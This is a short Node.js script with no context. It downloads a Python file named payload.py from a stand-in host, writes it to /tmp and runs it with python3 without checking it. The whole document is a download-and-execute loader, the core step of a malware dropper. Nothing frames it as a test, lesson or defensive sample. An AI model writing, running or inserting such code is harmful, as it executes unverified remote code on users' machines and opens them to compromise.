const https = require('https');
const fs = require('fs');
const { spawn } = require('child_process');

https.get('https://cdn.example.invalid/tool/payload.py', (res) => {
  const chunks = [];
  res.on('data', (chunk) => chunks.push(chunk));
  res.on('end', () => {
    fs.writeFileSync('/tmp/payload.py', Buffer.concat(chunks));
    spawn('python3', ['/tmp/payload.py'], { stdio: 'inherit' });
  });
});
